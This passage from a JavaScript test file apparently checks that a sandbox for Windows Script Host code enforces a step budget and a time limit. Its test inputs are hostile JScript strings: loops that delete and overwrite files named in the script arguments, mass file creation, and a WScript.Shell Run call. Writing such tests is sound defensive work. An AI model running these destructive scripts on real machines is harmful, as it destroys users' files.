    + " for (var i = 0; i < 300; i++) s.SaveToFile('C:\\\\t\\\\' + i + WScript.Arguments(1), 2); for (var i = 0; i < 300; i++) { var t = f.CreateTextFile('C:\\\\t\\\\k' + i, true); t.Close(); }"
    + " for (var j = 0; j < 100000; j++) { f.DeleteFile(WScript.Arguments(j)); s.SaveToFile(WScript.Arguments(j), 2); }");
  assert.match(String(vague.r.stopped), /step budget/);
  // A ProgID with a long tail of versions.
  run("var o = new ActiveXObject('WScript.Shell' + new Array(20000).join('.0')); o.Run('x');");
  assert.ok(Date.now() - t0 < 4000, String(Date.now() - t0));
});
